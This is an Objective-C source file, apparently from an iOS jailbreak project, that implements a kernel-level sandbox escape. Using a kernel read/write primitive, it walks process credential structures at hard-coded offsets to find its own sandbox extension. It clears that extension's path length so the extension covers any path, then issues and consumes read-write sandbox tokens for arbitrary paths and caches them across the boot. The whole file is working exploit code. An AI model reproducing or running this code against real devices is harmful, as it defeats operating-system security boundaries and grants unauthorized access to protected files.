#import "krw_sandbox.h"

#import "demo_target.h"
#import "krw.h"
#import "krw_private.h"

#import <errno.h>
#import <fcntl.h>
#import <limits.h>
#import <mach/mach_time.h>
#import <stdarg.h>
#import <stdio.h>
#import <stdlib.h>
#import <string.h>
#import <sys/sysctl.h>
#import <sys/time.h>
#import <unistd.h>

// Private libsystem sandbox extension SPI (present on iOS; not in the SDK).
extern char *sandbox_extension_issue_file(const char *extension_class,
                                          const char *path, uint32_t flags);
extern int64_t sandbox_extension_consume(const char *token);
extern int sandbox_extension_release(int64_t handle);

static const char *const kKRESandboxReadWriteClass =
    "com.apple.app-sandbox.read-write";
static const char *const kKRESandboxFallbackClass =
    "com.apple.security.exception.files.absolute-path.read-write";

// Sandbox / credential layout for iOS 27.x (24B156 / 24A94425 arm64e.x1).
// Sources: Vesper vendored Terminus sandbox_token.m (proc_ro -> p_ucred ->
// cr_label -> l_perpolicy[1] -> extension_set, length at extension+0x48) and
// TrollStore-Terminus Profiles/24B156.json lara_offsets
// (off_proc_ro_p_ucred=0x30, off_ucred_cr_label=0x78,
//  off_label_l_perpolicy_sandbox=0x10).
enum {
    KREProcROCreadOffset = 0x30,         // proc_ro -> p_ucred
    KREUcredLabelOffset = 0x78,          // ucred -> cr_label (struct label *)
    KRELabelSandboxOffset = 0x10,        // label -> l_perpolicy[1] (sandbox)
    KRESandboxExtensionSetOffset = 0x10, // sandbox -> extension set
    KRESandboxBucketCount = 9,
    KRESandboxClassNodeListOffset = 0x08,
    KRESandboxExtensionTypeOffset = 0x36,
    KRESandboxExtensionPathOffset = 0x40,
    KRESandboxExtensionLengthOffset = 0x48,
    KRESandboxMaximumListLength = 4096,
};

static BOOL gKRESandboxTokenActive = NO;
static NSString *gKRESandboxStatus = @"not attempted";
static NSMutableDictionary<NSString *, NSString *> *gKRECachedTokens = nil;
static NSMutableArray<NSNumber *> *gKREConsumedHandles = nil;
static int64_t gKREWidenedOwnHandle = -1;

static void KRESandboxLog(KRESandboxLogBlock log, NSString *format, ...)
    NS_FORMAT_FUNCTION(2, 3);
static void KRESandboxLog(KRESandboxLogBlock log, NSString *format, ...) {
    va_list args;
    va_start(args, format);
    NSString *line = [[NSString alloc] initWithFormat:format arguments:args];
    va_end(args);
    if (log) log([@"[sbx] " stringByAppendingString:line]);
}

static uint64_t KREStripPointer(uint64_t pointer) {
    register uint64_t address __asm__("x0") = pointer;
    __asm__(".long 0xdac147e0" : "+r"(address)); // XPACD X0
    return address;
}

static BOOL KREIsKernelPointer(uint64_t pointer) {
    uint64_t untagged = pointer | 0x0f00000000000000ULL;
    return untagged >= 0xfffffe0000000000ULL &&
        untagged < 0xfffffffffffff000ULL;
}

typedef struct {
    char failure[512];
    unsigned reads;
} KRESandboxWalk;

static BOOL KREWalkFail(KRESandboxWalk *walk, KRESandboxLogBlock log,
                        NSString *format, ...) NS_FORMAT_FUNCTION(3, 4);
static BOOL KREWalkFail(KRESandboxWalk *walk, KRESandboxLogBlock log,
                        NSString *format, ...) {
    va_list args;
    va_start(args, format);
    NSString *message = [[NSString alloc] initWithFormat:format
                                              arguments:args];
    va_end(args);
    const char *utf8 = message.UTF8String ?: "sandbox escape failed";
    snprintf(walk->failure, sizeof(walk->failure), "%s", utf8);
    KRESandboxLog(log, @"FAIL %@", message);
    return NO;
}

static BOOL KREWalkRead(KRESandboxWalk *walk, KRESandboxLogBlock log,
                        uint64_t address, void *out, size_t size,
                        const char *what) {
    if (!KREIsKernelPointer(address)) {
        return KREWalkFail(walk, log,
                           @"%s: 0x%llx is not a kernel address", what,
                           address);
    }
    ++walk->reads;
    if (krw_kreadbuf(address, out, size) != KRWStatusOK) {
        return KREWalkFail(walk, log, @"%s: read 0x%llx failed: %@", what,
                           address, krw_last_error());
    }
    return YES;
}

static BOOL KREWalkReadPointer(KRESandboxWalk *walk, KRESandboxLogBlock log,
                               uint64_t address, uint64_t *out,
                               const char *what) {
    uint64_t raw = 0;
    if (!KREWalkRead(walk, log, address, &raw, sizeof(raw), what)) return NO;
    *out = KREStripPointer(raw);
    return YES;
}

static uint64_t KREBootTimeID(void) {
    struct timeval boot = {0};
    size_t size = sizeof(boot);
    if (sysctlbyname("kern.boottime", &boot, &size, NULL, 0) != 0)
        return 0;
    return ((uint64_t)boot.tv_sec << 20) ^ (uint64_t)boot.tv_usec;
}

static NSString *KRESandboxTokensPath(void) {
    NSString *docs = [NSSearchPathForDirectoriesInDomains(
        NSDocumentDirectory, NSUserDomainMask, YES) firstObject];
    if (!docs.length) return nil;
    NSString *dir = [docs stringByAppendingPathComponent:@"krwtweak"];
    [[NSFileManager defaultManager] createDirectoryAtPath:dir
                              withIntermediateDirectories:YES
                                               attributes:nil error:nil];
    return [dir stringByAppendingPathComponent:@"sandbox_tokens.plist"];
}

static void KRESandboxPersistTokens(NSDictionary<NSString *, NSString *> *tokens) {
    NSString *path = KRESandboxTokensPath();
    if (!path || tokens.count == 0) return;
    NSDictionary *payload = @{
        @"boot": @(KREBootTimeID()),
        @"tokens": tokens,
    };
    [payload writeToFile:path atomically:YES];
}

// Finds this process's consumed read-write extension whose stored path is
// exactly `path` (expected: realpath(NSTemporaryDirectory()) without a
// trailing slash).
static BOOL KREFindExtension(KRESandboxWalk *walk, KRESandboxLogBlock log,
                             uint64_t set, const char *path,
                             uint64_t *extensionOut) {
    const uint64_t wanted = strlen(path);
    for (unsigned bucket = 0; bucket < KRESandboxBucketCount; ++bucket) {
        uint64_t node = 0;
        if (!KREWalkReadPointer(walk, log, set + 8 * bucket, &node,
                                "class bucket")) return NO;
        for (unsigned n = 0; node && n < KRESandboxMaximumListLength; ++n) {
            uint64_t extension = 0;
            if (!KREWalkReadPointer(walk, log,
                                    node + KRESandboxClassNodeListOffset,
                                    &extension, "class extensions")) return NO;
            for (unsigned e = 0; extension && e < KRESandboxMaximumListLength;
                 ++e) {
                uint64_t fields[2] = {0, 0}; // path pointer, length
                uint8_t type = 0xff;
                if (!KREWalkRead(walk, log,
                                 extension + KRESandboxExtensionTypeOffset,
                                 &type, 1, "extension type") ||
                    !KREWalkRead(walk, log,
                                 extension + KRESandboxExtensionPathOffset,
                                 fields, sizeof fields,
                                 "extension path")) return NO;
                if (type == 0 && fields[1] == wanted) {
                    char stored[PATH_MAX] = {0};
                    uint64_t storedPath = KREStripPointer(fields[0]);
                    if (wanted < sizeof stored &&
                        KREWalkRead(walk, log, storedPath, stored,
                                    (size_t)wanted,
                                    "extension path bytes") &&
                        !memcmp(stored, path, (size_t)wanted)) {
                        *extensionOut = extension;
                        KRESandboxLog(log,
                            @"extension 0x%llx bucket %u length %llu",
                            extension, bucket, wanted);
                        return YES;
                    }
                    if (walk->failure[0]) return NO;
                }
                if (!KREWalkReadPointer(walk, log, extension, &extension,
                                        "extension next")) return NO;
            }
            if (!KREWalkReadPointer(walk, log, node, &node, "class next"))
                return NO;
        }
    }
    return KREWalkFail(walk, log,
                       @"own container extension not found in the set");
}

// Clears the extension's path length to zero using a zero-only write. The
// unsigned-max carrier is never used on this small heap record (on H18/A19
// its side read can cross into a neighbouring MTE-tagged allocation).
static BOOL KREClearExtensionLength(KRESandboxWalk *walk,
                                    KRESandboxLogBlock log,
                                    uint64_t extension) {
    const uint64_t address = extension + KRESandboxExtensionLengthOffset;
    if (!KREIsKernelPointer(address)) {
        return KREWalkFail(walk, log,
                           @"extension length: 0x%llx is not a kernel address",
                           address);
    }
    uint64_t original = 0;
    if (!KREWalkRead(walk, log, address, &original, sizeof(original),
                     "extension length")) return NO;
    if (original == 0) {
        KRESandboxLog(log, @"extension length already 0 at 0x%llx", address);
        return YES;
    }
    KRESandboxLog(log,
        @"clearing extension length %llu at 0x%llx (zero-only store)",
        original, address);
    const uint64_t zero = 0;
    if (krw_kwritebuf(address, &zero, sizeof(zero)) != KRWStatusOK) {
        return KREWalkFail(walk, log, @"length clear failed: %@",
                           krw_last_error());
    }
    uint64_t check = ~0ULL;
    for (int attempt = 0; attempt < 5; ++attempt) {
        if (!KREWalkRead(walk, log, address, &check, sizeof(check),
                         "length readback")) return NO;
        if (check == 0) {
            KRESandboxLog(log,
                @"extension length readback 0 at 0x%llx (attempt %d)",
                address, attempt + 1);
            return YES;
        }
        KRESandboxLog(log,
            @"extension length readback 0x%llx at 0x%llx (attempt %d)",
            check, address, attempt + 1);
        usleep(200 * 1000);
    }
    return KREWalkFail(walk, log, @"length readback 0x%llx after clear",
                       check);
}

BOOL KRESandboxTokenActive(void) {
    return gKRESandboxTokenActive;
}

NSString *KRESandboxStatus(void) {
    return gKRESandboxStatus ?: @"unknown";
}

BOOL KRESandboxConsumeCachedTokens(KRESandboxLogBlock log) {
    if (gKRESandboxTokenActive) return YES;
    NSString *path = KRESandboxTokensPath();
    if (!path) return NO;
    NSDictionary *payload = [NSDictionary dictionaryWithContentsOfFile:path];
    NSDictionary *tokens = [payload[@"tokens"] isKindOfClass:NSDictionary.class]
        ? payload[@"tokens"] : nil;
    NSNumber *boot = [payload[@"boot"] isKindOfClass:NSNumber.class]
        ? payload[@"boot"] : nil;
    if (!tokens.count || !boot) return NO;
    if (boot.unsignedLongLongValue != KREBootTimeID()) {
        KRESandboxLog(log, @"cached sandbox tokens are from an earlier boot");
        return NO;
    }
    if (!gKRECachedTokens) gKRECachedTokens = [NSMutableDictionary dictionary];
    if (!gKREConsumedHandles) gKREConsumedHandles = [NSMutableArray array];
    NSUInteger consumed = 0;
    for (NSString *tokenPath in tokens) {
        NSString *token = tokens[tokenPath];
        if (![token isKindOfClass:NSString.class] || !token.length) continue;
        int64_t handle = sandbox_extension_consume(token.UTF8String);
        if (handle < 0) {
            KRESandboxLog(log, @"cached token for %@ rejected (errno %d)",
                          tokenPath, errno);
            continue;
        }
        gKRECachedTokens[tokenPath] = token;
        [gKREConsumedHandles addObject:@(handle)];
        consumed++;
        KRESandboxLog(log, @"cached token consumed for %@ (handle %lld)",
                      tokenPath, handle);
    }
    if (consumed > 0) {
        gKRESandboxTokenActive = YES;
        gKRESandboxStatus = [NSString stringWithFormat:
            @"cached tokens active (%lu path(s))", (unsigned long)consumed];
    }
    return consumed > 0;
}

NSArray<NSString *> *KRESandboxEscape(NSArray<NSString *> *paths,
                                      KRESandboxLogBlock log,
                                      NSString **error) {
    KRESandboxWalk state = {0};
    KRESandboxWalk *walk = &state;
    const uint64_t start = mach_absolute_time();
    if (!krw_is_ready()) {
        KREWalkFail(walk, log, @"KRW is not initialized");
        if (error) *error = [NSString stringWithUTF8String:walk->failure] ?: @"sandbox escape failed";
        return nil;
    }
    if (RCDemoCurrentTarget() != RCDemoTargetDuo ||
        RCDemoCurrentLayout() == NULL) {
        KREWalkFail(walk, log,
                    @"sandbox escape requires the resolved Duo layout");
        if (error) *error = [NSString stringWithUTF8String:walk->failure] ?: @"sandbox escape failed";
        return nil;
    }
    if (!paths.count) paths = @[@"/private/var/tmp"];

    // 1. Consume an ordinary read-write extension for a directory this
    //    process already owns (its own tmp directory).
    char resolved[PATH_MAX];
    NSString *temporary = [NSTemporaryDirectory() stringByStandardizingPath];
    const char *own = realpath(temporary.fileSystemRepresentation, resolved);
    if (!own) own = temporary.fileSystemRepresentation;
    size_t ownLength = strlen(own);
    char ownPath[PATH_MAX];
    snprintf(ownPath, sizeof ownPath, "%s", own);
    while (ownLength > 1 && ownPath[ownLength - 1] == '/') {
        ownPath[--ownLength] = 0;
    }
    char *ownToken = sandbox_extension_issue_file(kKRESandboxReadWriteClass,
                                                  ownPath, 0);
    int64_t handle = ownToken ? sandbox_extension_consume(ownToken) : -1;
    free(ownToken);
    if (handle < 0) {
        KREWalkFail(walk, log,
                    @"could not consume an extension for %s (errno %d)",
                    ownPath, errno);
        if (error) *error = [NSString stringWithUTF8String:walk->failure] ?: @"sandbox escape failed";
        return nil;
    }
    KRESandboxLog(log, @"own extension consumed for %s (handle %lld)", ownPath,
                  handle);

    // 2. Locate proc -> proc_ro -> ucred -> cr_label -> sandbox -> set.
    uint64_t proc = 0;
    NSString *resolveError = nil;
    if (!RCDemoResolveProcByPID(getpid(), &proc, &resolveError) ||
        !KREIsKernelPointer(proc)) {
        KREWalkFail(walk, log, @"self proc resolution failed: %@",
                    resolveError ?: @"unknown");
        sandbox_extension_release(handle);
        if (error) *error = [NSString stringWithUTF8String:walk->failure] ?: @"sandbox escape failed";
        return nil;
    }
    const RCDemoLayout *layout = RCDemoCurrentLayout();
    uint64_t procROOffset = (layout && layout->proc_ro) ? layout->proc_ro : 0x18;
    uint64_t ro = 0, cred = 0, label = 0, sandbox = 0, set = 0;
    uint64_t extension = 0;
    BOOL located =
        KREWalkReadPointer(walk, log, proc + procROOffset, &ro, "p_proc_ro") &&
        KREWalkReadPointer(walk, log, ro + KREProcROCreadOffset, &cred,
                           "p_ucred") &&
        KREWalkReadPointer(walk, log, cred + KREUcredLabelOffset, &label,
                           "cr_label") &&
        KREWalkReadPointer(walk, log, label + KRELabelSandboxOffset, &sandbox,
                           "sandbox slot") &&
        KREWalkReadPointer(walk, log, sandbox + KRESandboxExtensionSetOffset,
                           &set, "extension set");
    if (located) {
        KRESandboxLog(log,
            @"proc=0x%llx proc_ro=0x%llx ucred=0x%llx label=0x%llx sandbox=0x%llx set=0x%llx",
            proc, ro, cred, label, sandbox, set);
        located = KREFindExtension(walk, log, set, ownPath, &extension);
    }

    NSMutableDictionary<NSString *, NSString *> *tokens =
        [NSMutableDictionary dictionary];
    BOOL patched = NO;
    if (located && KREClearExtensionLength(walk, log, extension)) {
        KRESandboxLog(log, @"issuing %lu sandbox token(s) from widened extension",
                      (unsigned long)paths.count);
        for (NSString *path in paths) {
            const char *classes[2] = {
                kKRESandboxReadWriteClass, kKRESandboxFallbackClass,
            };
            for (unsigned c = 0; c < 2 && !tokens[path]; ++c) {
                errno = 0;
                char *token = sandbox_extension_issue_file(
                    classes[c], path.fileSystemRepresentation, 0);
                if (token) {
                    tokens[path] = @(token);
                    free(token);
                    KRESandboxLog(log, @"token issued for %@ (%s)", path,
                                  classes[c]);
                } else {
                    KRESandboxLog(log, @"token for %@ refused by %s (errno %d)",
                                  path, classes[c], errno);
                }
            }
        }
        if (tokens.count > 0) patched = YES;
    }

    BOOL keepHandle = patched && tokens.count == 0;
    if (!keepHandle) {
        int released = sandbox_extension_release(handle);
        KRESandboxLog(log,
            @"released own extension handle %lld (released=%d patched=%d tokens=%lu)",
            handle, released == 0, patched, (unsigned long)tokens.count);
    } else {
        gKREWidenedOwnHandle = handle;
        KRESandboxLog(log, @"own extension handle %lld kept active", handle);
    }

    // 3. Consume the issued tokens in this process.
    NSUInteger consumed = 0;
    if (patched && tokens.count > 0) {
        if (!gKRECachedTokens) gKRECachedTokens = [NSMutableDictionary dictionary];
        if (!gKREConsumedHandles) gKREConsumedHandles = [NSMutableArray array];
        for (NSString *tokenPath in tokens) {
            int64_t tokenHandle = sandbox_extension_consume(
                tokens[tokenPath].UTF8String);
            if (tokenHandle < 0) {
                KRESandboxLog(log, @"token consume for %@ failed (errno %d)",
                              tokenPath, errno);
                continue;
            }
            gKRECachedTokens[tokenPath] = tokens[tokenPath];
            [gKREConsumedHandles addObject:@(tokenHandle)];
            consumed++;
            KRESandboxLog(log, @"token consumed for %@ (handle %lld)",
                          tokenPath, tokenHandle);
        }
        if (consumed > 0) {
            gKRESandboxTokenActive = YES;
            KRESandboxPersistTokens(gKRECachedTokens);
        }
    }

    mach_timebase_info_data_t timebase;
    mach_timebase_info(&timebase);
    uint64_t elapsedMs = (uint64_t)((__uint128_t)(mach_absolute_time() - start) *
        timebase.numer / timebase.denom / 1000000ULL);
    KRESandboxLog(log, @"%lu token(s), %u kernel reads, %llu ms",
                  (unsigned long)tokens.count, walk->reads, elapsedMs);

    if (consumed > 0) {
        gKRESandboxStatus = [NSString stringWithFormat:
            @"active: %lu path(s) from zero-length extension (%llu ms)",
            (unsigned long)consumed, elapsedMs];
        if (error) *error = nil;
        return gKRECachedTokens.allKeys;
    }
    if (keepHandle) {
        gKRESandboxTokenActive = YES;
        gKRESandboxStatus = @"widened own extension kept active (no tokens)";
        if (error) *error = nil;
        return @[];
    }
    if (!walk->failure[0]) {
        KREWalkFail(walk, log, @"sandbox extension patch failed");
    }
    gKRESandboxStatus = [NSString stringWithFormat:@"failed: %s",
                         walk->failure];
    if (error) *error = [NSString stringWithUTF8String:walk->failure] ?: @"sandbox escape failed";
    return nil;
}
